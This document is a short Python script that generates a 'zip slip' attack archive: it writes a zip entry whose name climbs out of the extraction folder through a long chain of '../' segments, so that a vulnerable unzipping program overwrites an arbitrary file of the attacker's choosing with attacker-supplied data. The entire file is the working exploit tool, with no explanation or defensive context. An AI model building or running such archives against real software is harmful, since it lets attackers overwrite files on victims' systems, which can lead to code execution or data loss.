import zipfile
import os

if __name__ == '__main__':
    if len(os.sys.argv) != 4:
        print(f"Usage: {os.sys.argv[0]} <zip_name> <path_to_overwrite_file> <data_to_write>")
        exit(1)
    zip_name = os.sys.argv[1]
    path_to_overwrite_file = os.sys.argv[2]
    data_to_write = os.sys.argv[3]

    with zipfile.ZipFile(zip_name, 'w', zipfile.ZIP_DEFLATED) as zipf:
        zipf.writestr(f'hack/../../../../../../../../../../../../../../{path_to_overwrite_file}', data_to_write)
        print(f"File '{path_to_overwrite_file}' has been zipped as '{zip_name}'.")